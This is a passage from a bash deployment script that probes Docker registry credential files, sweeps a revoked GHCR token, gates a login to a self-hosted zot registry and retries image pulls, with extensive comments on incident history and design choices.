# config file to _GHCR_CFG_MARKER (#8036 1b). Form B, the `_login_kw` discipline: every value is a
# hardcoded token chosen from a `jq -e` EXIT STATUS whose output goes to /dev/null, so no config
# content (auth, username, helper name) ever reaches a variable, printf or logger — journald ships
# UNSCRUBBED to Better Stack. Every probe is `rc=0; … || rc=$?`: an unreadable file or unparseable
# JSON maps to a token, never to a `set -e` abort. jq absent ⇒ every token is `na`.
#   <label>_cfg         absent | unreadable | unparseable | present | na
#   <label>_ghcr_auth   inline | none | na     (.auths["ghcr.io"].auth, a non-empty string)
#   <label>_creds_store set | none | na        (.credsStore)
#   <label>_ghcr_helper set | none | na        (.credHelpers["ghcr.io"])
_GHCR_CFG_MARKER=""
_ghcr_cfg_probe() {
  local label="$1" path="$2" cfg="na" auth="na" store="na" helper="na" rc=0
  if command -v jq >/dev/null 2>&1; then
    # An ANCESTOR directory the caller cannot SEARCH makes `-e` false for a file that exists: the
    # deploy user probing /root/.docker/config.json (root's home is 0700, the GRANDPARENT) would
    # read `absent`, which is the wrong answer to exactly the root-vs-deploy question this marker
    # exists for. So walk every ancestor, root first, and stop at the first one that is a
    # directory the caller cannot search (a missing ancestor is a genuine `absent`).
    local anc="" part blocked=0
    local -a parts=()
    IFS=/ read -r -a parts <<<"${path%/*}"
    for part in "${parts[@]}"; do
      [[ -n "$part" ]] || continue
      anc="$anc/$part"
      [[ -d "$anc" ]] || break
      if [[ ! -x "$anc" ]]; then blocked=1; break; fi
    done
    if [[ "$blocked" == "1" ]]; then
      cfg="unreadable"
    elif [[ ! -e "$path" && ! -L "$path" ]]; then
      cfg="absent"
    elif [[ ! -f "$path" || ! -r "$path" ]]; then
      cfg="unreadable"
    else
      rc=0; jq -e 'type == "object"' "$path" >/dev/null 2>&1 || rc=$?
      if [[ "$rc" -ne 0 ]]; then
        cfg="unparseable"
      else
        cfg="present"
        rc=0; jq -e '.auths["ghcr.io"].auth | select(type == "string" and length > 0)' "$path" >/dev/null 2>&1 || rc=$?
        if [[ "$rc" -eq 0 ]]; then auth="inline"; else auth="none"; fi
        rc=0; jq -e '.credsStore | select(type == "string" and length > 0)' "$path" >/dev/null 2>&1 || rc=$?
        if [[ "$rc" -eq 0 ]]; then store="set"; else store="none"; fi
        rc=0; jq -e '.credHelpers["ghcr.io"] | select(type == "string" and length > 0)' "$path" >/dev/null 2>&1 || rc=$?
        if [[ "$rc" -eq 0 ]]; then helper="set"; else helper="none"; fi
      fi
    fi
  fi
  _GHCR_CFG_MARKER="${_GHCR_CFG_MARKER} ${label}_cfg=${cfg} ${label}_ghcr_auth=${auth} ${label}_creds_store=${store} ${label}_ghcr_helper=${helper}"
}

# #8036 1c split `ghcr_prelude_and_login()` into the three unrelated jobs it had grown into. The
# name had become actively misleading: the function's LARGEST responsibility was never the GHCR
# login, and deleting it wholesale with the login would have taken the SENTRY_* prefetch with it.
# `deploy_prelude()` was rejected as the replacement — "prelude" names WHEN the code runs, not
# what it does, so it moves the confusion to the next reader instead of removing it.
#
#   prefetch_deploy_secrets      refresh SENTRY_* from Doppler into THIS script's env
#   sweep_stale_registry_auth    remove the revoked ghcr.io auth from the deploy docker config
#   emit_registry_config_marker  the #8036 1b SOLEUR_DEPLOY_GHCR_CONFIG line
#
# THE CALL ORDER AT THE SINGLE CALL SITE IS LOAD-BEARING TWICE OVER, and the split is what makes
# that visible there rather than buried a hundred lines inside one function:
#   sweep BEFORE emit  — so the marker reports the POST-sweep state and can carry `swept=`.
#   sweep BEFORE zot_gate_and_login — so the zot login's write into the same config file is
#                        never racing the sweep's rewrite of it.

# prefetch_deploy_secrets: fetch the deploy-time secrets the pull + verify + telemetry need INTO
# this script's OWN env, before any pull/verify emitter. The existing resolve_env_file download
# runs AFTER pull+verify and hands secrets to the CONTAINER via --env-file, so those values are
# NEVER in this script's env at pull/verify time. Without this the WARN cosign telemetry is dark
# (SENTRY_* unset at verify time), blinding the soak gate the ENFORCE flip depends on.
# Best-effort + fail-open: a failed read just means a dark event, exactly as before.
prefetch_deploy_secrets() {
  local k
  if command -v doppler >/dev/null 2>&1 && [[ -n "${DOPPLER_TOKEN:-}" ]]; then
    # SENTRY_* refresh for the verify/pull telemetry curls.
    #
    # #7095 — PREFER THE BAKED VALUE; NEVER OVERWRITE IT WITH AN EMPTY READ. This loop used to be
    # `printf -v "$k" '%s' "$(doppler … 2>/dev/null || true)"`, which is an UNCONDITIONAL
    # assignment: on a revoked token the read yields "" and `printf -v` writes that empty string
    # over the value sourced from /etc/default/soleur-doppler-token at the top of this script
    # (verified: `X=preset; printf -v X %s "$(false || true)"` leaves X empty — bash does not skip
    # the assignment). Because this runs BEFORE zot_gate_and_login and before every pull/verify
    # emitter, that blanked all seven `[[ -n $SENTRY_INGEST_DOMAIN && … ]]` guards and took the
    # host Sentry-dark — silently destroying, ~1400 lines later, the exact mitigation the baking
    # exists to provide. It is why 341 unit failures over 5.7h paged nobody.
    #
    # Now: read through the instrument, and assign ONLY on a non-empty result. A failed read is
    # reported (SOLEUR_DEPLOY_CRED_FAIL) and leaves the baked value standing. `2 2 0` = 2 attempts,
    # 2s apart, no empty-retry — an rc=0 empty read is the server answering cleanly with nothing,
    # which a retry cannot fix, and these three have a baked fallback so there is nothing to wait for.
    for k in SENTRY_INGEST_DOMAIN SENTRY_PROJECT_ID SENTRY_PUBLIC_KEY; do
      # `secrets get <NAME> --plain` returns the bare value on stdout (never argv).
      _sentry_v=""
      _doppler_get_or_report "$k" _sentry_v 2 2 0 || true
      if [[ -n "$_sentry_v" ]]; then printf -v "$k" '%s' "$_sentry_v"; fi
      export "$k"
    done
    unset _sentry_v
  else
    # #8036 1c: this arm used to be `elif [[ -z "$ghcr_user" || -z "$ghcr_token" ]]`, a sibling of
    # the `if` above testing two locals that no longer exist. Deleting those two locals and
    # leaving the `elif` would expand two UNBOUND variables under `set -euo pipefail` and abort
    # the deploy AT THE PRELUDE — before any emitter runs. It is a plain `else` now, and its
    # message drops the GHCR clause it can no longer be about.
    logger -t "$LOG_TAG" "PRELUDE: doppler/DOPPLER_TOKEN unavailable — skipping SENTRY prefetch (baked values stand)"
  fi
}

# sweep_stale_registry_auth: remove the revoked `ghcr.io` credential from the docker config the
# deploy CLI actually presents, once per deploy, idempotently (#8036 1c).
#
# WHY IT IS NEEDED AT ALL. Deleting the login stops WRITING the entry; it does not remove the one
# already on disk. The 1b marker measured it on the live fleet: `effective=deploy_cfg`,
# `deploy_ghcr_auth=inline` — a revoked classic PAT, inline, in the config that is also mounted
# :ro into the ephemeral cosign verifier. That entry is why a *public* Sigstore image pull
# returned `denied` (GHCR refuses an authenticated request bearing a revoked token where it would
# have served the same bytes anonymously): `cosign_absent`, 89 times in 89 deploys.
#
# SCOPE: the DEPLOY config only ($GHCR_DOCKER_CONFIG, under /mnt/data). NOT ${HOME}/.docker.
# ci-deploy.sh runs under webhook.service with `ProtectHome=read-only` and /home absent from its
# ReadWritePaths, so a home write cannot succeed from this unit — it would fail SOFT (the `-w`
# test is false on a read-only mount) and therefore silently never sweep, while any acceptance
# criterion graded on `home_ghcr_auth=none` read `inline` forever. The home entry is a pre-#6565
# fossil written by no live code path (since the DOCKER_CONFIG relocation the deploy user's own
# logins go to $DEPLOY_DOCKER_CONFIG_DIR); it is OBSERVED by the marker below, not swept. #8036 1d
# stopped fresh boots writing root's config (below) but did not sweep either file on a running
# host: both are unreachable from this unit for the same structural reason, and both carry only
# the revoked value. `credential-persist-home-guard.test.sh` names the $HOME write as recurrence
# class #1 with its own CI gate — do not "fix" this by widening the scope.
#
# WHY `docker logout` AND NOT A HAND-ROLLED `jq` REWRITE: it is the registry's own removal verb
# and already this repo's idempotent-teardown idiom; it preserves the co-resident zot auths entry
# BY CONSTRUCTION rather than by a carefully-scoped `del()`; it writes the file with docker's own
# mode, which removes a `chmod --reference` hazard entirely; and it additionally clears a
# `credHelpers["ghcr.io"]` indirection that a `del(.auths…)` would leave behind.
#
# Sets SWEPT_STATE (yes|no|na) as an out-parameter for the marker. Never aborts the deploy.
SWEPT_STATE=na
sweep_stale_registry_auth() {
  local f="$GHCR_DOCKER_CONFIG"
  SWEPT_STATE=na
  # jq is a HARD dependency of the close criterion, and its absence must fail CLOSED, not quietly
  # pass: with no jq the sweep no-ops AND `_ghcr_cfg_probe` emits `*_ghcr_auth=na`, so the probe's
  # `deploy_ghcr_auth=none` requirement refuses the host rather than grading it clean.
  command -v jq >/dev/null 2>&1 || { SWEPT_STATE=na_nojq; return 0; }
  # Refuse a symlink: a rewrite would follow the LINK to a target under a path we did not vet,
  # and the marker's own probe is already symlink-aware — the two must agree.
  if   [[ ! -e "$f" && ! -L "$f" ]]; then SWEPT_STATE=na_absent;   return 0
  elif [[ -L "$f" ]];               then SWEPT_STATE=na_symlink;  return 0
  elif [[ ! -f "$f" ]];             then SWEPT_STATE=na_notfile;  return 0
  elif [[ ! -w "$f" ]];             then SWEPT_STATE=na_readonly; return 0
  fi

  # THREE INDEPENDENT CARRIERS OF A ghcr.io CREDENTIAL, and `docker logout` clears NONE of them
  # from the FILE:
  #   .auths["ghcr.io"]        an inline base64 PAT
  #   .credHelpers["ghcr.io"]  a per-registry helper indirection
  #   .credsStore              a GLOBAL helper. docker consults it for ghcr.io even with no auths
  #                            entry — and it is ALSO where the zot entry is stored, so it is
  #                            never deleted here; only the ghcr.io secret inside it is erased.
  #
  # MEASURED 2026-09-23 (docker 29.7.2, throwaway DOCKER_CONFIG, no network), four configs:
  #   inline auths only            -> rc 0, auths["ghcr.io"] REMOVED               (swept)
  #   auths + credHelpers[ghcr.io] -> rc 0, same "Removing login credentials" line,
  #                                   file BYTE-IDENTICAL                          (NOT swept)
  #   auths + credsStore           -> rc 0, same line, file BYTE-IDENTICAL         (NOT swept)
  #   credHelpers only, no auths   -> rc 0, nothing to remove                      (n/a)
  # An earlier revision of this function asserted the opposite — that logout "additionally clears
  # a credHelpers indirection that a del(.auths…) would leave behind". That is inverted: jq clears
  # it in all four cases and the verb clears it in one. docker/cli decides `loggedIn` from
  # AuthConfigs[reg] and then calls store.Erase(reg), which asks the HELPER to drop its secret and
  # leaves the config map untouched.
  #
  # So both are used, for the halves only each can do: the VERB asks the helper to erase the
  # stored secret (jq cannot), then JQ rewrites the file (the verb cannot). The post-state is then
  # re-read, because a telemetry token that reports an unverified attempt is how `swept=yes` came
  # to be emitted over a live revoked PAT.
  local _dirty=1
  jq -e '((.auths? // {}) | has("ghcr.io")) or ((.credHelpers? // {}) | has("ghcr.io"))' \
    "$f" >/dev/null 2>&1 || _dirty=0
  if [[ "$_dirty" == "0" ]]; then
    SWEPT_STATE=no                                # already clean: no write, mtime unchanged
    return 0
  fi

  # NO `DOCKER_CONFIG=` PREFIX. `$f` is `$GHCR_DOCKER_CONFIG` = "${DOCKER_CONFIG}/config.json",
  # and DOCKER_CONFIG is already exported to DEPLOY_DOCKER_CONFIG_DIR at the top of this file, so
  # `$(dirname "$f")` re-derived the value docker would use anyway. It also tripped the #6633
  # credential-persist-to-home guard, which requires every `DOCKER_CONFIG=<target>` site under a
  # ProtectHome=read-only unit to name a PROVABLY ABSOLUTE off-home path -- a command
  # substitution is not one, and the guard is right to refuse it rather than try to evaluate it.
  docker logout ghcr.io >/dev/null 2>&1 || true

  local _tmp
  _tmp="$(mktemp "${f}.sweep.XXXXXX" 2>/dev/null)" || { SWEPT_STATE=failed; return 0; }
  if jq 'if has("auths")       then .auths       |= del(.["ghcr.io"]) else . end
       | if has("credHelpers") then .credHelpers |= del(.["ghcr.io"]) else . end' \
       "$f" > "$_tmp" 2>/dev/null; then
    # mktemp already created it 0600; match the original so a deliberate mode survives the sweep.
    chmod --reference="$f" "$_tmp" 2>/dev/null || chmod 600 "$_tmp" 2>/dev/null || true
    mv -f "$_tmp" "$f" 2>/dev/null || { rm -f "$_tmp"; SWEPT_STATE=failed; return 0; }
  else
    rm -f "$_tmp"; SWEPT_STATE=failed; return 0
  fi

  # VERIFY, then report. `yes` now means "re-read and the file carries neither carrier", not
  # "a removal was attempted".
  if jq -e '(((.auths? // {}) | has("ghcr.io")) or ((.credHelpers? // {}) | has("ghcr.io"))) | not' \
      "$f" >/dev/null 2>&1; then
    SWEPT_STATE=yes
  else
    SWEPT_STATE=failed
  fi
  return 0
}

# emit_registry_config_marker: #8036 1b. ONE journald line describing the three docker configs a
# GHCR credential could come from, plus the `swept=` token 1c added. `effective=deploy_cfg` names
# the one the CLI presents ($DOCKER_CONFIG). home_cfg is the pre-#6565 location; root_cfg answers
# the root-vs-deploy split (a measured `unreadable` from the deploy user is itself the answer).
# Closed vocabulary only — never the username (GHCR_READ_USER is a personal login and this sink is
# unscrubbed). journald only, no Sentry: same volume rationale as the retired PRELUDE lines.
# SOLEUR_GHCR_CONFIG_ROOT_PATH is a TEST-ONLY override.
#
# READ `root_ghcr_auth=inline` AS EXPECTED, NOT AS A HALF-LANDED CHANGE. Before #8036 1d,
# cloud-init's boot-time `ghcr_login` ran as root with DOCKER_CONFIG unset and wrote
# /root/.docker/config.json. 1d deleted that login, so a host created after 1d reads no GHCR
# entry in root's config; a host created before it (web-1) keeps `inline` (a revoked value) for
# its lifetime, because nothing on a running host re-writes root's config. A reader seeing
# `deploy_ghcr_auth=none swept=yes root_ghcr_auth=inline` on web-1 is looking at a fully-landed 1c.
emit_registry_config_marker() {
  _GHCR_CFG_MARKER=""
  _ghcr_cfg_probe deploy "$GHCR_DOCKER_CONFIG"
  _ghcr_cfg_probe home "${HOME:-}/.docker/config.json"
  _ghcr_cfg_probe root "${SOLEUR_GHCR_CONFIG_ROOT_PATH:-/root/.docker/config.json}"
  # `swept=` sits with `effective=` because it is a DEPLOY-scoped fact, not a per-config one —
  # and its PRESENCE is what the #8036 close-criterion probe uses to tell a post-1c host from a
  # freshly provisioned PRE-1c one. `deploy_ghcr_auth=none` alone cannot: `docker login ghcr.io`
  # currently FAILS, and a failed login writes no auths entry, so a brand-new pre-1c host reads
  # `none` on its first deploy. The pre-1c script cannot emit this token at all.
  logger -t "$LOG_TAG" "SOLEUR_DEPLOY_GHCR_CONFIG effective=deploy_cfg swept=${SWEPT_STATE}${_GHCR_CFG_MARKER}"
  _GHCR_CFG_MARKER=""
}

# zot_gate_and_login: dark-launch gate for the self-hosted zot registry (#6122/ADR-096).
# Sets ZOT_ACTIVE=1 ONLY when zot is confirmed-configured-and-live: ZOT_REGISTRY_URL
# present in Doppler prd AND a fast /v2/ probe answers AND the pull cred logs in. Any
# miss leaves ZOT_ACTIVE=0, which since #8036 1c is TERMINAL for the deploy: there is no GHCR
# leg left to fall through to, so the only remaining tier is the same-version local-cache rescue
# (wg-dark-launch-deploy-gates). zot was provisioned and backfilled before the 2026-07-17
# cutover, so a miss here is an outage, not a pre-activation state. The zot `docker login` writes a second auths entry into
# the SAME $GHCR_DOCKER_CONFIG the cosign verifier mounts :ro — so Edge B (insecure .sig
# fetch auth) is satisfied ATOMICALLY with the pull cred. Fail-open: never aborts the
# deploy. Runs AFTER prefetch_deploy_secrets + sweep_stale_registry_auth (which prefetched
# SENTRY_*, swept the stale ghcr.io auth out of the shared config, and guarded
# doppler/DOPPLER_TOKEN). Token reaches `docker login` via --password-stdin (never argv).
# #6497: login stderr is NO LONGER discarded — the old `>/dev/null 2>&1` here is exactly why
# WEB-PLATFORM-5B was undiagnosable. It is captured INTO A VARIABLE (never a temp file — see
# _docker_login_capture for why that is a correctness property and not a preference), classified
# to a fixed enum (_docker_login_failure_class), and summarized by the closed-vocabulary
# _login_hatch; only the enum, an HTTP status code, and the hatch's integers/closed tokens reach
# a sink, never the raw text. Keeping the old "output is discarded so nothing leaks" claim would
# have left this function carrying a false comment about its own security posture — the very
# defect class this change exists to fix.
zot_gate_and_login() {
  ZOT_ACTIVE=0
  ZOT_GATE_STATUS="dark"
  # #7095 / plan 1.3b — THE GENERALISABLE RULE THIS INCIDENT TEACHES:
  #   ABSENCE OF A VALUE MUST NEVER SILENTLY SELECT A CODE PATH.
  # On 2026-07-30 this gate read an EMPTY `ZOT_REGISTRY_URL` as a meaningful CONFIGURATION state
  # ("dark, pre-provisioning"), never contacted zot at all, and fell through to an
  # unauthenticated GHCR pull of a private package — eight releases in a row, all under one
  # reason string, because the value was empty for a reason the code never asked about: the
  # host's boot-baked Doppler service token had been revoked.
  # So the dark branch now requires an explicit POSITIVE SENTINEL: there is genuinely nothing to
  # ask WITH (no doppler binary, or no DOPPLER_TOKEN) *and* no URL already in the env. That is
  # the only state permitted to claim pre-provisioning. Everything else — a token was present and
  # the read still produced nothing — is reported below as the read failure it is. The rule is
  # about EMPTY, not about zot: without it the next empty secret re-enters the same silent
  # fall-through under a different name.
  if ! command -v doppler >/dev/null 2>&1 || [[ -z "${DOPPLER_TOKEN:-}" ]]; then
    # TWO CAUSES, TWO REASONS, TWO REMEDIATIONS. Until #8036 1c both collapsed into
    # `no_credential_source`, which was survivable then because the deploy still went to GHCR and
    # `resolve_env_file` wrote a distinguishing `doppler_unavailable` / `doppler_token_missing`
    # into the state file. Post-1c the pull dies first, those two stage tokens are unreachable,
    # and this beacon is the only carrier — so collapsing them would mean "the host image lost
    # the doppler binary" and "the host's Doppler token is gone/revoked" are indistinguishable
    # from Sentry and Better Stack, and telling them apart would need an SSH session.
    local _nocred_reason="no_doppler_token"
    command -v doppler >/dev/null 2>&1 || _nocred_reason="no_doppler_binary"
    if [[ -z "$ZOT_REGISTRY_URL" ]]; then
      logger -t "$LOG_TAG" "ZOT_GATE: ZOT_REGISTRY_URL unset and no Doppler credential to read one with — no pull path (dark, pre-provisioning)"
      # #7103 R1 half (b) — FAIL LOUDLY instead of falling through silently to a registry known
      # to be dead. This was the ONLY gate arm with no degraded event: cred_read_failed,
      # probe_unreachable, creds_absent and login_failed all emit one, and this arm — the one the
      # 2026-08-01 second invocation actually took — emitted a journald line and returned 0.
      # Journald alone was not enough: the unit's own channel runs through vector, so "no errors"
      # was indistinguishable from "not shipping". The answer to THAT is R3's absence helper,
      # which reads the sink with a host-scoped positive control — not the Sentry beacon, which
      # is inert on this arm because its DSN components ship in the very file that is missing
      # here (see zot_gate_degraded_event's header). The durable carrier for this line is the
      # `ci-deploy` journald tag, which vector.toml allowlists.
      #
      # Control flow is UNCHANGED — still `return 0`, still fail-open. Converting this to a
      # terminal abort is #7103 B1 and is deliberately out of scope: a new abort path here would
      # break the #6090 baked-credential cold-boot route, i.e. it would turn a silent degradation
      # into a boot outage on the one host that has no replacement path.
      zot_gate_degraded_event "$_nocred_reason"
    else
      # ZOT_REGISTRY_URL IS set but there is no credential to log in with. Before #8036 1c this
      # arm returned silently because the deploy simply took the GHCR path; post-1c it is
      # TERMINAL, and a terminal state with no cause on any layer is the exact failure mode
      # zot_gate_degraded_event exists to prevent. Emitting here is what makes
      # `ZOT_GATE_STATUS=dark` joinable to a reason from Sentry alone.
      logger -t "$LOG_TAG" "ZOT_GATE: ZOT_REGISTRY_URL is set but there is no Doppler credential to authenticate with — no pull path (${_nocred_reason})"
      zot_gate_degraded_event "$_nocred_reason"
    fi
    return 0
  fi
  if [[ -z "$ZOT_REGISTRY_URL" ]]; then
    if ! _doppler_get_or_report ZOT_REGISTRY_URL ZOT_REGISTRY_URL; then
      # THE line whose absence made eight consecutive failures unreadable. It is deliberately
      # NOT terminal: `return 0` keeps this function's documented fail-open contract (a new abort
      # path here would break deploys for reasons unrelated to the credential, and would make the
      # #6090 baked-cred cold-boot path unreachable). Observability only — same control flow,
      # but it now says why. The terminal `doppler_read_failed` reason is a separate, later PR.
      ZOT_GATE_STATUS="cred_read_failed"
      logger -t "$LOG_TAG" "ZOT_GATE: doppler read FAILED rc=${CRED_RC} empty=${CRED_EMPTY} — the host cannot read its own credential source (NOT pre-provisioning)"
      # #7095 — SECOND, CREDENTIAL-INDEPENDENT TRANSPORT. journald→Vector→Better Stack is not
      # enough on its own here: vector.service runs `doppler run -- vector` off the SAME token and
      # survives only because it started before the revocation, so any restart takes this marker's
      # sole route off the box with it. The Sentry emit uses the BAKED DSN components, which now
      # survive a dead token (see prefetch_deploy_secrets), giving two independent vendors again.
      zot_gate_degraded_event cred_read_failed
      return 0
    fi
  fi
  # Reachability probe: a live OCI registry answers /v2/ with 200 (open) or 401 (auth
  # required); a down/unreachable host yields 000 (curl connect failure) → GHCR path.
  local code
  code="$(curl -s -o /dev/null -w '%{http_code}' --max-time "$ZOT_PROBE_TIMEOUT" "http://${ZOT_REGISTRY_URL}/v2/" 2>/dev/null || echo 000)"
  if [[ "$code" != "200" && "$code" != "401" ]]; then
    ZOT_GATE_STATUS="probe_unreachable"
    # MEASURED-BY: $code, the /v2/ http_code captured two lines up. curl emits 000 on connect
    # failure, so "unreachable" is the reading of a measurement, not a guess about one.
    logger -t "$LOG_TAG" "ZOT_GATE: /v2/ probe http=$code — no pull path (zot unreachable)"
    zot_gate_degraded_event probe_unreachable
    return 0
  fi
  # #7095: the same treatment as the URL read above. These two were also `2>/dev/null || true`,
  # so "not both present" was the only thing the fleet ever learned about a pull cred that could
  # not be read — indistinguishable from one that was never provisioned. Both reads are attempted
  # unconditionally (no short-circuit) so BOTH markers land: knowing that the user read fine and
  # only the token did not is a different diagnosis from neither answering.
  local zuser="" ztoken="" zu_ok=1 zt_ok=1
  _doppler_get_or_report ZOT_PULL_USER  zuser  || zu_ok=0
  _doppler_get_or_report ZOT_PULL_TOKEN ztoken || zt_ok=0
  if [[ "$zu_ok" == "0" || "$zt_ok" == "0" ]]; then
    ZOT_GATE_STATUS="cred_read_failed"
    logger -t "$LOG_TAG" "ZOT_GATE: ZOT_PULL_{USER,TOKEN} not both present — doppler read FAILED (user_ok=$zu_ok token_ok=$zt_ok) — no pull path (see the per-secret SOLEUR_DEPLOY_CRED_FAIL markers for rc/empty/err)"
    ztoken=""
    zot_gate_degraded_event creds_absent
    return 0
  fi
  # #6497: capture the login stderr instead of discarding it. `>/dev/null 2>&1` here was the
  # reason WEB-PLATFORM-5B was undiagnosable: it destroyed the one datum that says WHICH
  # failure this is, at the source, and the registry host is deny-all/no-SSH so zot's own
  # auth log is not shipped either. The stderr is classified to a fixed enum, and summarized by
  # the closed-vocabulary hatch, before anything leaves this function; the raw text is never
  # emitted and dies with the local when the function returns. No temp file — see
  # _docker_login_capture (a bare `mktemp` is an abort vector under `set -e` when /tmp is full,
  # which IS hypothesis H-C: the instrument would wedge prod in the scenario it diagnoses).
  if _docker_login_capture "$ZOT_REGISTRY_URL" "$zuser" "$ztoken"; then
    ZOT_ACTIVE=1
    ZOT_GATE_STATUS="active"
    logger -t "$LOG_TAG" "ZOT_GATE: active — docker login $ZOT_REGISTRY_URL ok (zot-primary)"
  else
    ZOT_GATE_STATUS="login_failed"
    local zclass zhttp zhatch
    zclass="$(_docker_login_failure_class "${LOGIN_ERR:-}")"
    zhttp="$(_docker_login_http_status "${LOGIN_ERR:-}")"
    # The subshell is the mechanism that makes this fail-open: it is the only construct measured
    # to contain BOTH a `set -u` unbound expansion AND a `set -e` nonzero rc. A broken hatch goes
    # dark; it can never abort the deploy.
    zhatch="$( ( _login_hatch "${LOGIN_ERR:-}" "${LOGIN_OUT_CHARS:-0}" "${LOGIN_RC:-}" ) || true )"
    LOGIN_ERR=""
    logger -t "$LOG_TAG" "ZOT_GATE: docker login $ZOT_REGISTRY_URL FAILED class=$zclass http=${zhttp:-none} ${zhatch:-} — no pull path (zot login failed)"
    zot_gate_degraded_event login_failed "$zclass" "$zhttp" "${zhatch:-}"
  fi
  LOGIN_ERR=""
  ztoken=""
}

# _pull_with_transient_retry <ref> <perr> (was _ghcr_pull_or_recover, #6400 + #6525): pull
# ${ref}:${TAG} and, on a TRANSIENT/network failure (classified from the stderr CONTENT, not the
# file path), retry with a bounded, capped backoff (PULL_TRANSIENT_RETRY_SLEEPS, default "2 4" =
# 2 retries, \u22646 s added wall-clock/leg) before giving up. This is the fix for the "first attempt
# fails, rerun succeeds" shape (#6525): pre-#6525 a transient stderr took the return-1 path with
# ZERO retries.
#
# The SECOND recovery class this function used to carry \u2014 AUTH-denied (#6400): re-fetch the prd
# GHCR cred, relogin, retry the pull exactly once \u2014 was deleted by #8036 1c along with the
# credential it depended on. See the note above the body.
#
# Returns 0 on success (first pull OR a recovered retry). On failure returns 1 and sets the global
# RECOVERY_STAGE for the caller's pull_failure_event tag: empty for a non-recoverable class
# (manifest/unknown \u2014 pull_failure_event fires byte-identically); transient_exhausted only when a
# TRANSIENT failure spent all its retries (the Sentry transient-vs-durable discriminator,
# #6415/#6565). Retry stays at ONE level \u2014 the caller (pull_image_with_fallback) does NOT retry.
# Fail-open: a miss leaves the terminal image_pull_failed state unchanged. `200>&-` closes the
# FD-200 advisory lock for the pull children (#5062), preserved.
# #8036 1c: `_ghcr_pull_or_recover` -> `_pull_with_transient_retry <ref> <perr>`. The auth-denied
# recovery leg (re-fetch the revoked PAT, re-login, retry the pull) was deleted with the rest of
# the host-side GHCR read path. What remains is REGISTRY-NEUTRAL and now serves the zot arm: the
# bounded transient-retry loop (#6525) plus the manifest/unknown arm.
#
# KEEPING IT IS THE WHOLE POINT. Deleting the function wholesale would have removed the pull
# path's ONLY retry — the zot arm was a bare `docker pull` with none — on the path that is about
# to carry production alone, and left the seven T-6525-* rows exercising nothing. So it takes a
# REF PARAMETER instead of reading the global `$IMAGE`, which also fixes a pre-existing
# ambiguity: on the zot arm `$IMAGE` is still the ghcr.io ref until after a successful pull, so
# every emitter inside this loop used to name a registry it had not contacted.
_pull_with_transient_retry() {
  local ref="$1" perr="$2"
  RECOVERY_STAGE=""
  # #6525 transient backoff schedule. PULL_TRANSIENT_RETRY_SLEEPS is a test-only override seam
  # (mirrors the SOLEUR_GHCR_READ_FILE precedent); tests pass "0 0" for a zero-sleep 2-retry loop.
  # UNSET (the prod default) → "2 4" = 2 retries, ≤6 s added wall-clock/leg. Setting it to "" (empty)
  # → an empty array → max=0 → DISABLES the transient retry — a deliberate operator break-glass lever.
  # Hence the `-` default (NOT `:-`): `:-` would substitute the default on an EMPTY value too, silently
  # defeating the disable lever; `-` substitutes only when UNSET, leaving an explicit "" empty. Prod
  # never sets the var (unset ⇒ default). Tests exercise all three: unset (T-6525-8), "0 0", "" (T-6525-9).
  # shellcheck disable=SC2206  # intentional word-split of the space-separated schedule into the array
  local -a _sleeps=( ${PULL_TRANSIENT_RETRY_SLEEPS-2 4} )
  local max=${#_sleeps[@]} attempt=0 detail
  while :; do
    if docker pull "${ref}:${TAG}" 200>&- 2>"$perr"; then
      # attempt>0 ⇒ we are here only after ≥1 TRANSIENT retry (attempt increments ONLY on the
      # transient arm below). Pre-1c this breadcrumb was also DISJOINT from a sibling `recovered`
      # emitted by the auth block; that block is gone, so `transient_recovered` is now the only
      # label this function emits. It names `$ref`, never the global $IMAGE.
      [[ "$attempt" -gt 0 ]] && pull_auth_recovery_event "${ref}:${TAG}" transient_recovered
      return 0
    fi
    # #8036 1c: the auth-denied recovery leg lived here. It classified the stderr as
    # `auth_denied` and then called `refetch_ghcr_and_relogin` to re-fetch the GHCR PAT and retry
    # the pull once. Both are gone: the PAT has been revoked since 2026-07-29, so the recovery
    # could not succeed, and there is no GHCR pull left for it to recover. #6400 AC3 anchored on
    # that leg's classifier CALL SHAPE, so it went with it — and the replacement anchor is written
    # WITHOUT quoting the retired call, because AC3 passed on an earlier draft of this very
    # comment (a bare-token assertion satisfied by prose explaining the deletion).
    #
    # `_pull_result_is_auth_denied` itself SURVIVES — `pull_failure_event` still calls it for its
    # `pull_result` classification, so an auth-shaped failure from zot is still labelled as one on
    # the way out; it just no longer triggers a recovery attempt against a second registry.
    detail="$(tail -c 400 "$perr" 2>/dev/null)"
    if _pull_result_is_transient "$detail" && (( attempt < max )); then
      # transient blip with retries left → back off and retry the SAME registry.
      sleep "${_sleeps[$attempt]}"; attempt=$((attempt + 1)); continue
    elif _pull_result_is_transient "$detail"; then
      # transient but retries SPENT (attempt == max) → tag the terminal-transient class so the
      # Sentry recovery_stage discriminates transient-exhausted from durable host-degradation
      # (#6415/#6565). Set ONLY here (deepen GAP-7), NEVER in the else below.
      RECOVERY_STAGE="transient_exhausted"
      return 1
    else
      # manifest_unknown / unknown → no retry, and NO false transient_exhausted tag. The gate
      # deliberately omits an explicit manifest arm (deepen GAP-5b): the transient regex is
      # verified non-overlapping with the manifest tokens, so a manifest stderr lands HERE with
      # EMPTY RECOVERY_STAGE — a transient→manifest tail is therefore carried by
      # pull_failure_event's own pull_result classification, not mislabeled transient_exhausted.
      return 1
    fi
  done
}

# pull_image_with_fallback <image_kind>: pull $IMAGE:$TAG from zot — the SOLE registry since
# #8036 1c deleted the host-side GHCR read path (#6122/ADR-096). The name is kept because the
# function DOES still have a fallback, just not a registry one: `_try_local_cache_reload`.
# image_kind ∈ {web, inngest} (beacon tag only). On success it reassigns the GLOBAL IMAGE to the
# registry-qualified repo actually pulled, so verify_image_signature + every downstream docker
# create/run follow the SAME registry — image ref + docker auth + cosign .sig target move
# together. Emits a registry_pull_event breadcrumb (`zot` on success, `local-cache` on a rescue;
# `ghcr-fallback` has had no emit site since 1c); pull_failure_event on total failure.
#
# RETURN CONTRACT, POST-1c: returns 1 when the single registry fails AND the local-cache rescue
# does not apply. The rescue is NARROW — same-version `web` only — so for the inngest site and
# for every new-version deploy there is no tier at all between a zot miss and image_pull_failed. It is NOT "both registries failed" any more — a zot miss is terminal for every
# inngest deploy and for every new-version web deploy, because the rescue is same-version `web`
# only. The caller aborts and the OLD container stays live (downtime-safe). FD-200 advisory lock
# is closed for the pull children (#5062).
# _try_local_cache_reload <image_kind>: last-resort rescue for a same-version `web` reload
# (#6512). The item-4 seccomp redeploy targets v<running_version> — the image the container is
# ALREADY running — the EXACT immutable @sha256 bits already live in production (cosign-checked at
